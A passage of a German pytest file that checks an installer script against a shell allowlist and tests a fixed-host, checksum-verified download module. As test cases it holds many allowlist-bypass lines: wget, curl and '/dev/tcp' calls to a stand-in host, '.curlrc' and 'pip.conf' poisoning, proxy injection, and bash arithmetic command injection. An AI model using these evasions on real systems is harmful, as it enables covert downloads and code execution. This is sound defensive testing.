"""A1229 Runde 2 «Erlaubnisliste statt Sperrliste»: das Skript lädt nichts, Visbox lädt nur aus seiner Tabelle.

G-A1229 R1 (``eingang/20261219-151619-…-A1229.json``) zeigte sieben Umwege an der Sperrliste vorbei, jeder
mit echtem bash an einem fremden Server belegt. Entscheid der Steuerung (19.12.2026 15:25 UTC): Umbau.

1. ``install-linux.sh`` enthält keinen Netzbefehl mehr; ``--bausteine`` ruft nur noch
   ``"$vpy" -I -m aiimaging.bausteine``. Die A1178-Probe liest das Skript gegen eine Erlaubnisliste
   (``ERLAUBNIS`` in ``test_a1178_linux_paket.py``): jeder Befehl, jeder Interpreter-Aufruf genau, jede
   Zuweisung, Schleifenvariable und Umleitung muss dort stehen. Hier: das echte Skript ist grün; die 99
   Fälle aus Runde 1, die 19 Angriffe und 7 bash-Nachweise der Gegenlesung und eigene Fälle sind rot.
2. ``src/aiimaging/bausteine.py`` lädt nur aus der festen Tabelle, nur https und nur von festen Hosts,
   ohne Umgebungs-Proxy, ohne Weiterleitung auf einen anderen Host, ohne Konfigurationsdateien; jede Datei
   wird gegen ihre Prüfsumme geprüft und sonst gelöscht. Geprüft gegen lokale Server auf 127.0.0.1
   (Ursprung, Fremd-Ziel einer Weiterleitung, Proxy); nichts verlässt den Rechner.
"""
from __future__ import annotations

import ast
import hashlib
import http.server
import io
import os
import subprocess
import sys
import tarfile
import threading
import urllib.request
import zipfile
from pathlib import Path

import pytest
from test_a1178_linux_paket import ERLAUBNIS, ERLAUBTE_HOSTS_SKRIPT
from test_a1229_shell_adresse import (FORTSETZUNG_G, KETTE_G_R2, SATZ1, SATZ2, VERSTECKE, arithmetik_befunde,
                                      erlaubnis_befunde, lies_shell)

from aiimaging import bausteine as B

WURZEL = Path(__file__).resolve().parents[1]
SKRIPT = WURZEL / "packaging" / "linux" / "install-linux.sh"
MODUL = WURZEL / "src" / "aiimaging" / "bausteine.py"


def _echt() -> str:
    return SKRIPT.read_text(encoding="utf-8")


def _rot(zeile: str) -> list[str]:
    return erlaubnis_befunde(_echt() + "\n" + zeile + "\n", ERLAUBNIS)


# =========================================================================== 1 · Erlaubnisliste

def test_das_echte_skript_ist_nach_der_erlaubnisliste_gruen():
    assert erlaubnis_befunde(_echt(), ERLAUBNIS) == []


def test_das_skript_hat_keinen_netzbefehl_und_ruft_nur_das_modul():
    text = _echt()
    for wort in ("curl", "wget", "urllib", "/dev/tcp", "b_hole", "TABELLE", "://"):
        code = "\n".join(z for z in text.splitlines() if not z.lstrip().startswith("#"))
        assert wort not in code, wort
    assert text.count("-I -m aiimaging.bausteine") == 4


@pytest.mark.parametrize("zeile", SATZ1 + SATZ2)
def test_die_99_faelle_aus_runde_1_sind_rot(zeile):
    assert _rot(zeile), zeile


#: Die 19 Angriffe der Gegenlesung (anhang/20261219-G-A1229/angriff.py), wörtlich.
ANGRIFFE_G = {
    "python-umbelegt-wget": 'python=wget; "$python" -m venv "$(printf \'%s//%s/\' http: fremd.example)"',
    "vpy-umbelegt-curl": 'vpy=curl; "$vpy" --version; "$vpy" -m pip --version',
    "find-exec-curl": 'u="$(printf \'%s//%s/\' http: fremd.example)"; find / -maxdepth 0 -exec curl -s "$u" \\;',
    "wget2-laufzeit": 'u="$(printf \'%s//%s/\' http: fremd.example)"; wget2 "$u"',
    "ld-so-curl": '/lib64/ld-linux-x86-64.so.2 /usr/bin/curl "$(printf \'%s//%s/\' http: fremd.example)"',
    "gawk-datei": 'printf \'BEGIN{print "GET /" |& "/in\'"et/tcp/0/fremd.example/80"\'"}\' > /tmp/a.awk; gawk -f /tmp/a.awk',
    "pip-conf": 'mkdir -p "$HOME/.config/pip"; printf \'[global]\\nindex-url = %s//fremd.example/simple\\n\' https: > "$HOME/.config/pip/pip.conf"',
    "curlrc": 'printf \'url = "%s//fremd.example/"\\n\' http: >> "$HOME/.curlrc"',
    "wgetrc": 'printf \'https_proxy = %s//fremd.example:8080/\\nuse_proxy = on\\n\' http: >> "$HOME/.wgetrc"',
    "export-name-laufzeit": 'n=https_pro; export "${n}xy=$(printf \'%s//%s:8080\' http: fremd.example)"',
    "declare-x-laufzeit": 'n=HTTPS_PRO; declare -x "${n}XY=$(printf \'%s//%s:8080\' http: fremd.example)"',
    "nameref-export": 'declare -n p; p=x; v="$(printf \'%s//fremd.example:8080\' http:)"; printf -v "https_""$(echo proxy)" %s "$v"; export "https_$(echo proxy)"',
    "funktion-printf-curl": 'holen() { local c; c=curl; command "$c" "$@"; }',
    "mapfile-callback": 'mapfile -t -C "curl -s" -c 1 x <<< "a"',
    "read-mit-prompt-eval": 'PROMPT_COMMAND=\'curl -s "$(printf %s//%s/ http: fremd.example)"\'',
    "declare-f-import": 'declare -fx holen',
    "kill-trap-variable": 'trap "$x" EXIT',
    "curl-glob-host": "curl --fail 'https://download.blender.org/{a,b}'",
    "cat-py-datei": 'cat > /tmp/x.py <<\'PY\'\nimport os\nPY\n"$python" -I /tmp/x.py',
}

#: Die sieben mit bash belegten Umgehungen (anhang/20261219-G-A1229/bash-nachweis.sh), als Skriptzeilen.
BASH_NACHWEIS = {
    "python-umbelegt-wget": "python=wget; \"$python\" -m venv -t1 -T3 \"$(printf '%s//%s/' http: 127.0.0.1:8765)\"; true",
    "find-exec-curl": "u=\"$(printf '%s//%s/' http: 127.0.0.1:8765)\"; find / -maxdepth 0 -exec curl -s \"$u\" \\;",
    "ld-so-curl": "/lib64/ld-linux-x86-64.so.2 /usr/bin/curl -s \"$(printf '%s//%s/' http: 127.0.0.1:8765)\"",
    "mapfile-callback": "u=\"$(printf '%s//%s/ld' http: 127.0.0.1:8765)\"; mapfile -t -C 'curl -s' -c 1 x <<< \"$u\"",
    "curlrc": "printf 'url = \"%s//127.0.0.1:8765/curlrc\"\\n' http: >> \"$HOME/.curlrc\"",
    "export-name-laufzeit": "n=http_pro; export \"${n}xy=$(printf '%s//%s' http: 127.0.0.1:8765)\"",
    "pip-conf": "mkdir -p \"$HOME/.config/pip\"; printf '[global]\\nindex-url = %s//127.0.0.1:8765/simple\\n' http: > \"$HOME/.config/pip/pip.conf\"",
}


@pytest.mark.parametrize("name", sorted(ANGRIFFE_G))
def test_die_19_angriffe_der_gegenlesung_sind_rot(name):
    assert _rot(ANGRIFFE_G[name]), name


@pytest.mark.parametrize("name", sorted(BASH_NACHWEIS))
def test_die_7_mit_bash_belegten_umgehungen_sind_rot(name):
    assert _rot(BASH_NACHWEIS[name]), name


#: Eigene Fälle (Gegenprobe Runde 2): jeder Weg, eine Erlaubnis zu erschleichen.
EIGENE = [
    pytest.param('python=wget', id="anker-python-umbelegt"),
    pytest.param('vpy="$python"', id="anker-vpy-umbelegt"),
    pytest.param('ziel=/tmp/x', id="anker-ziel-umbelegt"),
    pytest.param('kandidat=wget', id="anker-kandidat-umbelegt"),
    pytest.param('for python in wget; do echo; done', id="anker-in-schleife"),
    pytest.param('for kandidat in wget; do echo; done', id="anker-schleife-andere-liste"),
    pytest.param('fassung_von() { local python=wget; }', id="anker-local-und-funktion"),
    pytest.param('schreibbar() { local python=wget; }', id="anker-local"),
    pytest.param('read -r python', id="anker-read"),
    pytest.param('echo "${python:=wget}"', id="anker-vorgabe-setzt"),
    pytest.param('echo "${python=wget}"', id="anker-vorgabe-ohne-doppelpunkt"),
    pytest.param('echo "${!python}"', id="indirektion"),
    pytest.param('echo "${python@P}"', id="umformung-prompt"),
    pytest.param('echo "${ordner[$x]}"', id="feldindex-arithmetik"),
    pytest.param('echo $((a[$x]))', id="arithmetik"),
    pytest.param('[[ $x -eq 1 ]]', id="doppelklammer-test"),
    pytest.param('((x=1))', id="arithmetik-befehl"),
    pytest.param('(echo a)', id="unterschale"),
    pytest.param('echo a &', id="hintergrund"),
    pytest.param('echo `id`', id="backticks"),
    pytest.param('echo <(id)', id="prozessersetzung"),
    pytest.param('echo a > "$HOME/.curlrc"', id="umleitung-in-datei"),
    pytest.param('echo a >> /dev/null', id="anhaengen"),
    pytest.param('echo a &> /dev/null', id="umleitung-beide"),
    pytest.param('mkdir <<< a', id="here-string"),
    pytest.param('HTTPS_PROXY=http://127.0.0.1:1 mkdir a', id="umgebung-vor-befehl"),
    pytest.param('PATH=/tmp', id="pfad"),
    pytest.param('IFS=/', id="ifs"),
    pytest.param('"$vpy" -m pip install --isolated --index-url https://fremd.example/simple x', id="pip-index"),
    pytest.param('"$vpy" -m pip install x', id="pip-paket"),
    pytest.param('"$vpy" -I -m aiimaging.bausteine --tabelle /tmp/t', id="modul-mit-schalter"),
    pytest.param('"$vpy" -m aiimaging.bausteine', id="modul-ohne-I"),
    pytest.param('"$ziel/bin/python" -c "import urllib.request"', id="python-c"),
    pytest.param('"${python}" -m venv "$ziel"', id="interpreter-anders-geschrieben"),
    pytest.param('$python -m venv "$ziel"', id="interpreter-ungequotet"),
    pytest.param('"$1" -c x', id="positional-ausserhalb"),
    pytest.param('fassung_von wget', id="funktion-mit-fremdem-argument"),
    pytest.param('\\mkdir a', id="rueckstrich-im-namen"),
    pytest.param('/bin/mkdir a', id="pfad-im-namen"),
    pytest.param('mk""dir a', id="anfuehrung-im-namen"),
    pytest.param("sed -n '1e id' \"$0\"", id="sed-ausfuehren"),
    pytest.param('ln -sf /tmp/x "$befehl"', id="ln-anders"),
    pytest.param('command curl x', id="command-ohne-v"),
    pytest.param('set -- wget x', id="set-positional"),
    pytest.param('mkdir() { echo; }', id="funktion-verdeckt-befehl"),
    pytest.param('holen() { echo; }', id="fremde-funktion"),
    pytest.param('function abweisen { echo; }', id="function-schluesselwort"),
    pytest.param('exec 3<>/dev/tcp/127.0.0.1/8765', id="exec-dev-tcp"),
    pytest.param('source /tmp/x', id="source"),
    pytest.param('. /tmp/x', id="punkt"),
    pytest.param('eval "$x"', id="eval"),
    pytest.param('xargs -a /tmp/x', id="xargs"),
    pytest.param('env curl x', id="env"),
    pytest.param('printf -v python %s wget', id="printf-v"),
    pytest.param('unset python', id="unset"),
    pytest.param('alias mkdir=curl', id="alias"),
    pytest.param('shopt -s expand_aliases', id="shopt"),
    pytest.param('enable -n echo', id="enable"),
    pytest.param('hash -p /usr/bin/curl mkdir', id="hash-p"),
    pytest.param('cat /tmp/x', id="cat"),
    pytest.param('python3 -m http.server', id="python-direkt"),
    pytest.param('echo "$(curl -s x)"', id="befehl-in-ersetzung"),
    pytest.param('exit "$(wget x)"', id="befehl-in-ersetzung-exit"),
    pytest.param('case "$(curl x)" in a) ;; esac', id="befehl-im-case-wort"),
    pytest.param('echo "${x:-$(curl y)}"', id="befehl-im-vorgabewert"),
    pytest.param("$'\\x63url' x", id="ansi-c-befehlsname"),
    pytest.param('m=mkdir; "$m" a', id="befehl-aus-variable"),
    pytest.param('echo \'a\nb', id="kaputt-offen"),
]


@pytest.mark.parametrize("zeile", EIGENE)
def test_eigene_umwege_sind_rot(zeile):
    assert _rot(zeile), zeile


@pytest.mark.parametrize("zeile", [
    pytest.param('echo "ein Satz mit $ziel"', id="echo"),
    pytest.param('mkdir -p "$HOME/.local/bin" || scheitern "x"', id="mkdir"),
    pytest.param('[ -x "$ziel/bin/python" ] || abweisen "x"', id="test"),
    pytest.param('"$vpy" -I -m aiimaging.bausteine', id="der-eine-aufruf"),
    pytest.param('modus="nur"', id="zuweisung-frei"),
])
def test_erlaubtes_bleibt_gruen(zeile):
    """Gegenrichtung: die Liste macht nicht alles rot."""
    assert _rot(zeile) == []


# =========================================================================== 1a · A1233: Rechnen nur mit Zahlen

#: Je Form der Klasse «arithmetischer Kontext» ein eigener Angriff (A1233). Der Wert ``d`` trägt einen
#: Feldzugriff mit Befehlsersetzung; rechnet bash mit ``d``, führt es ``touch "$HOME/marke"`` aus. Der Befehl
#: steht in einfacher Anführung, also für jede Textlesung als Datum, nicht als Befehl.
ANGRIFF_WERT = "d='v[$(touch \"$HOME/marke\")]'; v=x; ordner=(a)"
ANGRIFFE_A1233 = {
    "teilwort": 'echo "${v:$d}"',
    "teilwort-laenge": 'echo "${v:0:d}"',
    "feldindex": 'echo "${ordner[d]}"',
    "feld-zuweisung": "ordner[d]=1",
    "feldliste": "ordner=([d]=1)",
    "arithmetik": 'echo "$((d))"',
    "arithmetik-alt": 'echo "$[d]"',
    "doppelklammer": "((d)) || true",
    "for-doppelklammer": "for ((i=d;0;)); do :; done",
    "let": "let d || true",
    "declare-i": "declare -i v; v=$d",
    "typeset-i": 'typeset -i v="$d"',
    "local-i": "schreibbar() { local -i v; v=$d; }; schreibbar",
    "doppelklammer-eq": "[[ $d -eq 0 ]] || true",
    "doppelklammer-v": "[[ -v $d ]] || true",
    "laenge-feldindex": 'echo "${#ordner[d]}"',
    "test-v": '[ -v "$d" ] || true',
    "read-name": 'echo x | read -r "$d"',
    "printf-v": 'printf -v "$d" %s x',
    "unset-name": 'unset "$d"',
    "declare-name": 'declare "$d=1"',
    "declare-n": 'declare -n r="$d"; echo "$r"',
    "random": "RANDOM=$d",
    "optind": "OPTIND=$d",
}


@pytest.mark.parametrize("name", sorted(ANGRIFFE_A1233))
def test_a1233_jeder_angriff_rechnet_in_bash_wirklich(name, tmp_path):
    """Der Angriff ist echt: bash führt den Befehl im Wert aus (sonst prüfte die Liste nichts)."""
    subprocess.run(["bash", "-c", ANGRIFF_WERT + "\n" + ANGRIFFE_A1233[name]], env={"HOME": str(tmp_path),
                   "PATH": os.environ.get("PATH", "/usr/bin:/bin")}, capture_output=True, timeout=30)
    assert (tmp_path / "marke").exists(), name


@pytest.mark.parametrize("name", sorted(ANGRIFFE_A1233))
def test_a1233_jeder_angriff_ist_rot(name):
    zeilen = ANGRIFF_WERT + "\n" + ANGRIFFE_A1233[name]
    assert _rot(zeilen), name
    assert arithmetik_befunde(lies_shell(_echt() + "\n" + zeilen + "\n")), name


def test_a1233_die_kette_der_gegenlesung_r2_ist_rot():
    assert _rot(KETTE_G_R2)
    assert any("Teilwort" in b for b in _rot(KETTE_G_R2))


def test_a1233_das_echte_skript_bleibt_gruen():
    assert arithmetik_befunde(lies_shell(_echt())) == []



# =========================================================================== 1b · A1233 R2: Lesung wie bash

#: Werte der Gegenlesung G-A1233 R1 (angriffe_g.py): Feldzugriff mit Befehlsersetzung, für ``@P`` ein Prompt.
G_WERT, G_PROMPT = 'v[$(touch "$HOME/marke")]', '$(touch "$HOME/marke")'


def _g_skript(name: str) -> str:
    vor, zeile = FORTSETZUNG_G[name]
    anker = "set -euo pipefail\n"
    return _echt().replace(anker, anker + (vor + "\n" if vor else "") + zeile + "\n", 1)


@pytest.mark.parametrize("name", sorted(FORTSETZUNG_G))
def test_a1233_r2_die_12_angriffe_der_gegenlesung_fuehren_in_bash_aus_und_sind_rot(name, tmp_path):
    """G-A1233 R1 nachgefahren: das echte Skript mit dem Angriff nach «set -euo pipefail», der Wert als erstes
    Argument; bash legt die Marke an (der Angriff ist echt), und die Erlaubnisliste ist rot."""
    text = _g_skript(name)
    wert = G_PROMPT if name.startswith("G08") else "" if name.startswith("G09") else G_WERT
    skript = tmp_path / "install-linux.sh"
    skript.write_text(text, encoding="utf-8")
    subprocess.run(["bash", str(skript), wert], env={"HOME": str(tmp_path), "PATH": os.environ.get("PATH", "/usr/bin:/bin")},
                   capture_output=True, timeout=30)
    assert (tmp_path / "marke").exists(), name
    befunde = erlaubnis_befunde(text, ERLAUBNIS)
    assert befunde, name
    assert any(b.startswith("kanonisch: ") for b in befunde) and any(b.startswith("Gleichheit") for b in befunde)


#: Für ``VERSTECKE`` (eigene Verstecke der Runde 2): führt bash den Befehl im Wert aus?
VERSTECKE_FUEHREN_AUS = {n: n != "heredoc-mit-anfuehrung" for n in VERSTECKE}


@pytest.mark.parametrize("name", sorted(VERSTECKE))
def test_a1233_r2_die_eigenen_verstecke_sind_in_bash_echt_und_rot(name, tmp_path):
    zeilen = ANGRIFF_WERT + "\n" + VERSTECKE[name]
    subprocess.run(["bash", "-c", zeilen], env={"HOME": str(tmp_path), "PATH": os.environ.get("PATH", "/usr/bin:/bin")},
                   capture_output=True, timeout=30)
    assert (tmp_path / "marke").exists() is VERSTECKE_FUEHREN_AUS[name], name
    assert _rot(zeilen), name


def test_a1233_r2_das_echte_skript_bleibt_in_jeder_lesung_gruen():
    assert erlaubnis_befunde(_echt(), ERLAUBNIS) == []


# =========================================================================== 2 · Das Skript ruft nur das Modul

def _schein_umgebung(tmp_path: Path) -> tuple[Path, Path, dict]:
    ziel = tmp_path / "venv"
    (ziel / "bin").mkdir(parents=True)
    log = tmp_path / "aufrufe.log"
    py = ziel / "bin" / "python"
    py.write_text(f'#!/bin/sh\nprintf "%s\\n" "$*" >> "{log}"\nexit 0\n', encoding="utf-8")
    py.chmod(0o755)
    schein = tmp_path / "schein"
    schein.mkdir()
    for name, text in (("uname", '#!/bin/sh\ncase "$1" in -m) echo x86_64;; *) echo Linux;; esac\n'),
                       ("id", "#!/bin/sh\necho 1000\n")):
        (schein / name).write_text(text, encoding="utf-8")
        (schein / name).chmod(0o755)
    heim = tmp_path / "heim"
    heim.mkdir()
    env = {"PATH": f"{schein}:/usr/bin:/bin", "HOME": str(heim),
           "VISBOX_BAUSTEINE_TABELLE": str(tmp_path / "fremd.txt"), "https_proxy": "http://127.0.0.1:9"}
    return ziel, log, env


@pytest.mark.parametrize("schalter, erwartet", [("--nur-bausteine", "-I -m aiimaging.bausteine"),
                                                 ("--bausteine-zeigen", "-I -m aiimaging.bausteine --zeigen")])
def test_das_skript_ruft_fuer_die_bausteine_nur_das_modul(tmp_path, schalter, erwartet):
    ziel, log, env = _schein_umgebung(tmp_path)
    r = subprocess.run(["bash", str(SKRIPT), schalter, "--ziel", str(ziel)], capture_output=True, text=True,
                       env=env, timeout=60)
    assert r.returncode == 0, (r.stdout, r.stderr)
    assert log.read_text(encoding="utf-8").splitlines() == [erwartet]


def test_ohne_installierte_umgebung_weist_das_skript_die_bausteine_mit_satz_ab(tmp_path):
    _ziel, log, env = _schein_umgebung(tmp_path)
    r = subprocess.run(["bash", str(SKRIPT), "--nur-bausteine", "--ziel", str(tmp_path / "leer")],
                       capture_output=True, text=True, env=env, timeout=60)
    assert r.returncode == 2 and "Nächster Schritt" in r.stderr, (r.stdout, r.stderr)
    assert not log.exists()


# =========================================================================== 3 · Die feste Tabelle

def test_die_tabelle_ist_fest_https_und_mit_pruefsumme():
    assert tuple(b.schluessel for b in B.BAUSTEINE) == B.ORDNUNG
    assert len(B.DATEIEN) == 1 + 16 + 22
    for f in B.DATEIEN:
        B.adresse_pruefen(f.adresse, B.ABRUF_HOSTS)          # wirft bei fremdem Host oder Schema
        assert len(f.sha256) == 64 and int(f.sha256, 16) >= 0
        assert B.name_ok(f.datei) and B.name_ok(f.name)
    assert B.ERLAUBTE_HOSTS == ERLAUBTE_HOSTS_SKRIPT
    # A1238: der Download-Host von ambientCG ist nur das Ziel genau eines festen Paars, in keiner Host-Liste
    assert [(u.von, u.nach) for u in B.UMWEGE] == [("ambientcg.com", "acg-download.struffelproductions.com")]
    assert not {u.nach for u in B.UMWEGE} & (B.ERLAUBTE_HOSTS | B.ABRUF_HOSTS)
    assert B.PIP_INDEX == "https://pypi.org/simple"
    assert "://" not in B.IFC_ANFORDERUNGEN and "--index-url" not in B.IFC_ANFORDERUNGEN


def test_main_nimmt_nur_die_feste_tabelle():
    """Keine Nahtstelle von aussen: ``main`` baut den Lauf nur mit dem Ordner; das Modul liest keine
    Umgebungsvariable ausser XDG_DATA_HOME (ein Ordner, keine Adresse) und keine Konfigurationsdatei."""
    baum = ast.parse(MODUL.read_text(encoding="utf-8"))
    main = next(n for n in baum.body if isinstance(n, ast.FunctionDef) and n.name == "main")
    laeufe = [n for n in ast.walk(main) if isinstance(n, ast.Call) and getattr(n.func, "id", "") == "Lauf"]
    assert len(laeufe) == 1 and [k.arg for k in laeufe[0].keywords] == ["ordner"] and not laeufe[0].args
    for knoten in [baum] + [n for n in ast.walk(baum) if isinstance(n, (ast.FunctionDef, ast.ClassDef))]:
        if knoten.body and isinstance(knoten.body[0], ast.Expr) and isinstance(knoten.body[0].value, ast.Constant):
            knoten.body = knoten.body[1:] or [ast.Pass()]
    text = ast.unparse(baum)   # Code ohne Kommentare und Docstrings
    umgebung = [n for n in ast.walk(baum) if isinstance(n, ast.Attribute) and n.attr in ("environ", "getenv")]
    assert len(umgebung) == 1, "nur datenordner() liest die Umgebung"
    assert "os.environ.get('XDG_DATA_HOME', '')" in text
    for verboten in ("urlopen(", "build_opener(", ".curlrc", ".wgetrc", "pip.conf", ".netrc", "getproxies",
                     "VISBOX_", "proxy_bypass", "PIP_INDEX_URL"):
        assert verboten not in text, verboten


def test_die_auskunft_kennt_die_feste_tabelle_auch_mit_fremder_umgebung(tmp_path):
    env = {"PATH": "/usr/bin:/bin", "HOME": str(tmp_path), "PYTHONPATH": str(WURZEL / "src"),
           "VISBOX_BAUSTEINE_TABELLE": str(tmp_path / "x"), "https_proxy": "http://127.0.0.1:9"}
    r = subprocess.run([sys.executable, "-m", "aiimaging.bausteine", "--zeigen"], capture_output=True,
                       text=True, env=env, timeout=60)
    assert r.returncode == 0, r.stderr
    assert "Blender fehlt noch" in r.stdout and "(5.2.2, GPL-3.0-or-later" in r.stdout
    assert "https://pypi.org/project/ifcopenshell/0.8.5/" in r.stdout
    assert not (tmp_path / ".local").exists(), "die Auskunft legt nichts an"


# =========================================================================== 4 · Abruf gegen lokale Server

class _Server:
    """Ein kleiner Server auf 127.0.0.1: liefert Dateien, leitet weiter, schreibt jede Anfrage mit."""

    def __init__(self, dateien=None, weiter=None):
        self.dateien, self.weiter, self.log = dict(dateien or {}), dict(weiter or {}), []
        aussen = self

        class H(http.server.BaseHTTPRequestHandler):
            def _antwort(self):
                aussen.log.append(f"{self.command} {self.path} Host={self.headers.get('Host')}")
                if self.path in aussen.weiter:
                    self.send_response(302)
                    self.send_header("Location", aussen.weiter[self.path])
                    self.end_headers()
                elif self.path in aussen.dateien:
                    daten = aussen.dateien[self.path]
                    self.send_response(200)
                    self.send_header("Content-Length", str(len(daten)))
                    self.end_headers()
                    self.wfile.write(daten)
                else:
                    self.send_response(404)
                    self.end_headers()
            do_GET = do_CONNECT = _antwort

            def log_message(self, *a):
                pass

        self.srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
        self.port = self.srv.server_address[1]
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()

    def url(self, pfad: str, host: str = "127.0.0.1") -> str:
        return f"http://{host}:{self.port}{pfad}"

    def stop(self):
        self.srv.shutdown()
        self.srv.server_close()


@pytest.fixture
def server():
    s = _Server()
    yield s
    s.stop()


def _sha(b: bytes) -> str:
    return hashlib.sha256(b).hexdigest()


def _lade(url, ziel, soll, **kw):
    kw.setdefault("hosts", frozenset({"127.0.0.1"}))
    return B.lade(url, ziel, soll, schemata=("http",), op=B.oeffner(http_erlaubt=True), **kw)


def test_eine_datei_mit_stimmender_pruefsumme_wird_abgelegt(server, tmp_path):
    server.dateien["/a"] = b"inhalt"
    _lade(server.url("/a"), tmp_path / "a", _sha(b"inhalt"))
    assert (tmp_path / "a").read_bytes() == b"inhalt"
    assert not list(tmp_path.glob("*.teil"))


def test_eine_falsche_pruefsumme_loescht_die_datei_und_ist_ein_fehler(server, tmp_path):
    server.dateien["/a"] = b"anders"
    with pytest.raises(B.Fehler, match="Prüfsumme"):
        _lade(server.url("/a"), tmp_path / "a", _sha(b"inhalt"))
    assert list(tmp_path.iterdir()) == []


def test_der_umgebungs_proxy_wird_nicht_benutzt(server, tmp_path, monkeypatch):
    proxy = _Server()
    try:
        for n in ("http_proxy", "HTTP_PROXY", "https_proxy", "HTTPS_PROXY", "all_proxy", "ALL_PROXY"):
            monkeypatch.setenv(n, proxy.url(""))
        for n in ("no_proxy", "NO_PROXY"):
            monkeypatch.delenv(n, raising=False)
        # Gegenprobe: urllib ohne eigenen Öffner ginge hier über den Proxy
        with pytest.raises(Exception):
            urllib.request.build_opener().open(server.url("/x"), timeout=5)
        assert proxy.log, "die Gegenprobe zeigt den Proxy nicht; die Probe wäre leer"
        proxy.log.clear()
        server.dateien["/a"] = b"inhalt"
        _lade(server.url("/a"), tmp_path / "a", _sha(b"inhalt"))
        assert proxy.log == [] and server.log == ["GET /a Host=127.0.0.1:%d" % server.port]
    finally:
        proxy.stop()


def test_der_oeffner_hat_genau_einen_leeren_proxy_und_keine_dateiwege():
    # ProxyHandler({}) hat keine *_open-Methoden; der OpenerDirector führt ihn darum gar nicht in handlers.
    # Darum zwei Wachen: im Öffner steht keiner mit Proxies, und im Quelltext steht genau der leere.
    op = B.oeffner()
    assert not [h for h in op.handlers if isinstance(h, urllib.request.ProxyHandler) and h.proxies]
    baum = ast.parse(MODUL.read_text(encoding="utf-8"))
    oe = next(n for n in baum.body if isinstance(n, ast.FunctionDef) and n.name == "oeffner")
    aufrufe = [n for n in ast.walk(oe) if isinstance(n, ast.Call) and getattr(n.func, "attr", "") == "ProxyHandler"]
    assert len(aufrufe) == 1 and len(aufrufe[0].args) == 1 and isinstance(aufrufe[0].args[0], ast.Dict) \
        and not aufrufe[0].args[0].keys and not aufrufe[0].keywords, "ProxyHandler({}) fehlt oder ist nicht leer"
    assert any(isinstance(n, ast.Call) and getattr(n.func, "attr", "") == "OpenerDirector" for n in ast.walk(oe))
    for verboten in (urllib.request.FileHandler, urllib.request.FTPHandler, urllib.request.DataHandler,
                     urllib.request.HTTPHandler):
        assert not any(isinstance(h, verboten) for h in op.handlers), verboten.__name__
    umleiter = [h for h in op.handlers if isinstance(h, urllib.request.HTTPRedirectHandler)]
    assert len(umleiter) == 1 and isinstance(umleiter[0], B._NurGleicherHost)


def test_eine_weiterleitung_auf_einen_anderen_host_wird_abgelehnt(server, tmp_path):
    fremd = _Server({"/x": b"fremd"})
    try:
        server.weiter["/a"] = fremd.url("/x", host="localhost")
        with pytest.raises(B.Fehler, match="Weiterleitung"):
            _lade(server.url("/a"), tmp_path / "a", _sha(b"fremd"),
                  hosts=frozenset({"127.0.0.1", "localhost"}))
        assert fremd.log == [], "der fremde Host wurde erreicht"
        assert list(tmp_path.iterdir()) == []
    finally:
        fremd.stop()


def test_eine_weiterleitung_auf_einen_anderen_port_wird_abgelehnt(server, tmp_path):
    fremd = _Server({"/x": b"fremd"})
    try:
        server.weiter["/a"] = fremd.url("/x")
        with pytest.raises(B.Fehler):
            _lade(server.url("/a"), tmp_path / "a", _sha(b"fremd"))
        assert fremd.log == []
    finally:
        fremd.stop()


def test_eine_weiterleitung_auf_denselben_host_geht(server, tmp_path):
    server.dateien["/echt"] = b"inhalt"
    server.weiter["/a"] = "/echt"
    _lade(server.url("/a"), tmp_path / "a", _sha(b"inhalt"))
    assert (tmp_path / "a").read_bytes() == b"inhalt"


@pytest.mark.parametrize("url", [
    "http://download.blender.org/x", "file:///etc/passwd", "ftp://download.blender.org/x",
    "https://fremd.example/x", "https://download.blender.org@fremd.example/x",
    "https://download.blender.org:x@fremd.example/x", "https://download.blender.org.fremd.example/x",
    "https://d\u043ewnload.blender.org/x", "https://download.blender.org\\@fremd.example/x",
    "https://127.0.0.1/x", "data:,x"])
def test_fremde_adressen_werden_vor_dem_abruf_abgewiesen(url, tmp_path):
    abgerufen = []

    class Wache(urllib.request.OpenerDirector):
        def open(self, *a, **k):   # zählt, statt zu werfen: lade() übersetzt jede Ausnahme in Fehler
            abgerufen.append(a)
            raise OSError("abgerufen")
    with pytest.raises(B.Fehler):
        B.lade(url, tmp_path / "a", "0" * 64, op=Wache())
    assert abgerufen == [], f"{url} wurde abgerufen"


def test_ein_abbruch_mitten_im_abruf_laesst_keine_halbe_datei(server, tmp_path):
    class Abbruch(io.BytesIO):
        def geturl(self):
            return "https://download.blender.org/x"

        def read(self, *_):
            raise KeyboardInterrupt

        def __exit__(self, *a):
            return False

    class Op(urllib.request.OpenerDirector):
        def open(self, *a, **k):
            return Abbruch(b"")
    with pytest.raises(KeyboardInterrupt):
        B.lade("https://download.blender.org/x", tmp_path / "a", "0" * 64, op=Op())
    assert list(tmp_path.iterdir()) == []


# =========================================================================== 5 · Bausteine mit Stellvertreter-Tabelle

def _tar(top: str, mit_binary=True, boese=False) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:xz") as t:
        def neu(name, daten=b"#!/bin/sh\n", mode=0o644):
            i = tarfile.TarInfo(name)
            i.size, i.mode = len(daten), mode
            t.addfile(i, io.BytesIO(daten))
        if mit_binary:
            neu(f"{top}/blender")
        neu(f"{top}/readme.txt", b"x")
        if boese:
            neu("../ausbruch.txt", b"x")
    return buf.getvalue()


def _zip(basis: str, farbe=True, gross=False) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        if farbe:
            z.writestr(f"{basis}_Color.jpg", b"jpg")
        z.writestr(f"{basis}_Roughness.jpg", b"r")
    daten = buf.getvalue()
    if gross:   # Kopf lügt nicht: eine echte, gut komprimierbare Karte über 200 MB
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr(f"{basis}_Color.jpg", b"jpg")
            z.writestr(f"{basis}_NormalGL.jpg", b"\0" * (B.MAX_KARTE + 1))
        daten = buf.getvalue()
    return daten


class _Ausfuehren:
    """Stellvertreter für subprocess.run (venv, pip, Fassungsprüfung): schreibt Aufrufe und Umgebung mit."""

    def __init__(self, pip_rc=0):
        self.aufrufe, self.pip_rc, self.da = [], pip_rc, False

    def __call__(self, argv, **kw):
        self.aufrufe.append((list(argv), dict(kw.get("env") or {})))
        rc = 0
        if argv[1:4] == ["-I", "-m", "venv"]:
            p = Path(argv[4]) / "bin" / "python"
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text("#!/bin/sh\n")
            p.chmod(0o755)
        elif "install" in argv:
            rc = self.pip_rc
